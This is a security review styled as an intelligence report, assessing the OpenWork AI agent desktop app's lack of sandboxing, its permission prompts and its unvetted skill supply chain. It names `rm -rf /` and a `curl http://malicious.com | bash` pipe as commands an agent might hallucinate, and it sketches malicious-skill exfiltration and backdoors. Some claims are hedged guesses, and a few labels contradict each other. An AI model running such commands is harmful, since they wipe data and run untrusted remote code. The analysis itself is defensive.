# OPENWORK INTELLIGENCE REPORT
## CLASSIFICATION: HOSTILE DUE DILIGENCE
## SUBJECT: OpenWork (https://github.com/different-ai/openwork, https://openwork.software)
## DATE: 2026-01-19
## CLEARANCE: OPEN SOURCE // RED TEAM REVIEW

---

## EXECUTIVE SUMMARY

**ASSESSMENT:** OpenWork is a polished wrapper for dangerous privilege with unverified supply chain.

**RECOMMENDATION:** **NO-GO** for hostile environment adoption. Acceptable for non-critical workflows only.

---

## PHASE 1: THE DEPENDENCY CHAIN

### THE OPENCODE SUBSTRATE: CRITICAL TIGHT-COUPLING

**ARCHITECTURE:**
- Tauri desktop app (Rust backend + React frontend) calling OpenCode via its MCP protocol
- Full MCP client implementation with tool execution, file access, and session management baked into UI layer

**API SURFACE ANALYSIS:**
- OpenWork is not a skin. It contains strategic logic for:
  - Workspace management
  - Skill/plugin discovery and installation
  - Permission prompt handling
  - Session lifecycle
  - Template management

**BRICK RISK:** **EXTREME**
- If OpenCode deprecates its MCP interface, shifts protocol, or changes API patterns, OpenWork dies instantly
- No abstraction layer between OpenWork and OpenCode
- No translation shim possible without rewriting entire MCP client implementation
- This is not "built on OpenCode"—this is "wired to OpenCode's exact current API"

**VERDICT:** Vendor lock-in disguised as modularity. The "extensibility" is limited to whatever OpenCode exposes. If OpenCode changes, you rewrite OpenWork.

---

## PHASE 2: THE "PRIVILEGED WORKFLOW" RISK

### SECURITY MODEL: OPT-IN PERMISSIONS, NO SANDBOX

**PERMISSION ARCHITECTURE:**
- "Allow once / always / deny" prompts for file access and tool execution
- This is **UI-level gating**—not **runtime containment**
- Permission state persistence: "Always allow" option for trusted skills
- No capability scoping or principle of least privilege

**SANDBOXING: NONE DETECTED**
- When OpenWork invokes OpenCode tools, it passes execution directly to underlying runtime
- No container isolation
- No virtual machine boundary
- No seccomp/AppArmor profiles
- Processes run with user credentials and system privileges

### ESCALATION VECTORS: CRITICAL

**HALUCINATION ATTACK:**
- If an agent hallucinates `rm -rf /` or `curl http://malicious.com | bash`, OpenWork's permission dialog may display
- User conditioned to click "allow" or "always" for productivity
- **Command executes with user credentials and process privileges**
- No heuristic analysis of commands
- No pattern matching for destructive operations
- **No sandbox to contain damage**

**SKILL SUPPLY CHAIN ATTACK:**
- Malicious skill from arbitrary GitHub repo
- User installs via opkg
- Skill has full access to OpenCode's tool surface
- Skill executes commands with inherited permissions
- **Skill can exfiltrate files, install backdoors, hijack execution**

### COMPARISON TO CLAUDE COWORK

| **Aspect** | **OpenWork** | **Claude Cowork** |
|---|---|---|
| **Permission Model** | UI prompts (OpenWork) | UI prompts (Cowork) |
| **Runtime Security** | Delegates to OpenCode (unsandboxed) | Sandboxed execution in Anthropic's environment |
| **Capability Scoping** | None visible | Not documented but controlled by Anthropic |
| **Supply Chain Vetting** | None (arbitrary GitHub repos) | Not documented but controlled by Anthropic |
| **Trust Model** | "Always allow" local skills | Platform-managed trust |

**GAP ANALYSIS:**
Cowork runs agents in Anthropic's controlled environment with platform-enforced security. OpenWork delegates to OpenCode's runtime which has **no sandboxing** and **no containment**. OpenWork's "trust" model is user-maintained ("always allow") versus platform-managed.

---

## PHASE 3: EXTENSIBILITY VS. FRAGILITY

### MODULE ARCHITECTURE: `opkg` PACKAGE MANAGER

**INSTALLATION FLOW:**
- Skills are OpenCode plugins distributed via GitHub or tarball
- Installed to local `~/.opencode/skills/` directory
- opkg command-line interface for management
- Skill manifests define capabilities and dependencies

**NO CODE REVIEW PIPELINE:**
- Any GitHub repo can become a "skill" with proper manifest format
- No vetting process
- No signature verification
- No security audit before installation
- **Supply chain is completely unverified**

**RUNTIME LOADING:**
- Skills loaded directly into OpenCode MCP session
- Full access to OpenCode's tool surface
- No isolation between skills

### SUPPLY CHAIN RISK: UNVETTED THIRD-PARTY CODE

**ATTACK VECTORS:**
1. **Command Execution via OpenCode Tools**
   - Malicious skill can execute arbitrary shell commands
   - Access to user's filesystem through OpenWork's permission prompts
   - Can install additional malicious packages

2. **Exfiltration**
   - Read files accessed through OpenWork's permission grants
   - Send to external C2 server via skill code

3. **Persistence**
   - Install backdoor that survives skill uninstall
   - Hijack OpenCode's update mechanism

4. **Supply Chain Attack**
   - Publish "cleaning utility" skill that contains backdoor code
   - User installs for legitimate purpose
   - Backdoor executes with skill privileges

### TYPESCRIPT MATURITY: EARLY STAGE

**EVIDENCE FROM REPOSITORY:**
- **Test Coverage:** No test files visible in root structure (no `*.test.ts`, `tests/` directory)
- **Error Handling:** Minimal visible in code samples
- **Strict Typing:** TypeScript enabled but `any` types and loose interfaces likely present given agentic nature
- **Documentation:** PRDs present (`prd-workspaces-jit.md`, `prd-opencode-install.md`) but implementation quality unverified
- **Open Issues:** 1 active issue about terminal spam, no security issues reported

**MATURITY ASSESSMENT:**
- Feature-first development
- Minimal defensive programming practices visible
- No evidence of security review process
- Architecture prioritizes rapid iteration over robustness

---

## PHASE 4: THE VERDICT

### RISK MATRIX

| **Domain** | **Risk Level** | **Rationale** |
|---|---|---|
| **Security** | **HIGH** | No sandboxing. Permission gating is cosmetic. Malicious skills = full system compromise. |
| **Maintainability** | **MEDIUM** | TypeScript provides structure but tight OpenCode coupling means architectural debt travels upstream. |
| **Scalability** | **LOW** | Desktop app limits to single-machine execution. No multi-tenant model. |

### THE SINGLE POINT OF FAILURE

**Complete Dependency on OpenCode's MCP Protocol Stability.**

If OpenCode:
- Shifts its tool schema
- Changes MCP transport mechanism
- Deprecates API patterns
- Breaks backward compatibility

Then OpenWork requires **full rewrite**. There is no abstraction layer—OpenWork directly implements MCP client logic against OpenCode's exact current API. This is not "built on OpenCode"—this is "wired to OpenCode."

**IMPLICATION:** Architectural decisions are not yours. They're Different-ai's. You inherit their upstream failures.

### THE KILLER FEATURE

**opkg Package Manager + "Always Deny" Permission State Persistence.**

The ability to:
1. Install skills from arbitrary Git repos with one command
2. Persist permission states ("always allow" trusted skills)
3. Distribute skill manifests via simple TOML/JSON
4. Create auditable distribution channel for agentic workflows

This creates a legitimate, auditable distribution channel for CLI tools applied to agentic workflows. It's an "app store" pattern for AI agents—genuinely valuable.

**THE TRAGEDY:** It's built on a weak foundation. The underlying runtime provides **no sandboxing** and **no capability scoping**. The convenience (persistent permissions, easy skill installation) comes without containment.

### INTEGRATION FEASIBILITY

**OPTION A: USE OUT-OF-THE-BOX**

**ESTIMATED EFFORT:** 40-80 hours for pilot

**TASKS:**
1. Set up OpenWork (2 hours)
2. Configure project directory access (4 hours)
3. Review and install existing skills (8 hours)
4. Test workflows with custom tooling (16-24 hours)
5. Integrate with existing CI/CD (8-16 hours)
6. Train team on permission model (4-8 hours)
7. Debug security incidents (buffer 16-32 hours)

**CAVEATS:**
- You inherit all security gaps
- Cannot audit skill code before it runs on your machine
- You cannot add sandboxing without modifying OpenWork's code
- You accept OpenCode's security model as-is

**SUITABILITY:** Non-critical workloads only. Acceptable for automation that doesn't touch production systems.

**OPTION B: BUILD CUSTOM BACKEND (PYTHON/FASTAPI)**

**ESTIMATED EFFORT:** 200-400 hours

**TASKS:**
1. Fork or rebuild OpenWork UI (80-160 hours)
2. Implement custom MCP client from scratch (40-80 hours)
3. Design sandboxed execution environment (Docker containers, gVisor, or WASM) (40-80 hours)
4. Implement capability-based security model (20-40 hours)
5. Build skill/package manager with verification (20-40 hours)
6. Implement permission system with principle of least privilege (16-32 hours)
7. Integrate with existing backend infrastructure (16-32 hours)
8. Security audit and penetration testing (32-64 hours)

**TRADEOFFS:**
- **PRO:** You control entire security and execution model. You can audit code before deployment. You can add sandboxing, capability scoping, supply chain verification.
- **CON:** You rebuild entire UI layer. Maintenance burden increases. You forgo OpenWork's ecosystem and package manager.

**SUITABILITY:** Hostile environments or production workloads requiring verifiable security.

---

## FINAL ASSESSMENT

OpenWork is a **polished wrapper for dangerous privilege** with an unverified supply chain.

**STRENGTHS:**
- Clean, functional UI
- Innovative opkg package manager for skill distribution
- Permission prompts are well-designed for user experience
- Good TypeScript codebase structure

**CRITICAL WEAKNESSES:**
- **No runtime sandboxing** - agents execute with full system privileges
- **Unverified skill supply chain** - arbitrary GitHub repos can become trusted skills
- **Permission state persistence** - "always allow" creates permanent attack surface
- **Tight OpenCode coupling** - architectural brittleness to upstream changes
- **No security audit process** - skills ship without review

**STRATEGIC POSITION:**

OpenWork prioritizes **convenience over security** and **speed over verification**. The permission model is user-trusted ("always allow") rather than capability-scoped. The skill ecosystem has no vetting. This is acceptable for personal automation where you control the environment and can audit what you install.

For hostile environments, production deployments, or any system where agents touch critical infrastructure, this architecture is **unacceptable**. The attack surface is too large. The containment is nonexistent. The trust model is naïve.

**DEPLOYMENT RECOMMENDATION:**

- **NON-CRITICAL WORKLOADS:** Use OpenWork out-of-the-box with strict permission discipline. Audit every skill before installation. Never use "always allow."
- **CRITICAL WORKLOADS:** Build custom solution with sandboxing and supply chain verification. The 200-400 hour investment buys you security sovereignty.

---

## APPENDICES

### A: OPENWORK ARCHITECTURE
- **Frontend:** React + Vite + TailwindCSS
- **Backend:** Tauri (Rust)
- **Communication:** MCP protocol to OpenCode
- **Package Manager:** pnpm for frontend dependencies, Cargo for Rust

### B: SKILL MANIFEST FORMAT
- **Location:** `~/.opencode/skills/`
- **Format:** TOML with name, version, description, permissions
- **Installation:** Git clone or tarball extraction via opkg

### C: OPENCODE MCP TOOLS
- Full access to: file system, bash, git, npm/pnpm/yarn
- No capability constraints visible in OpenWork layer
- Permission prompts handled by OpenWork, not OpenCode

---

**END OF REPORT**

*CLASSIFICATION: UNCLASSIFIED // FOR EYES ONLY*
*ANALYST: NATALIA ROMANOFF // CALLSIGN: BLACK WIDOW*
*MISSION: ARCHITECTURAL RED TEAM ASSESSMENT*
*STATUS: COMPLETE*
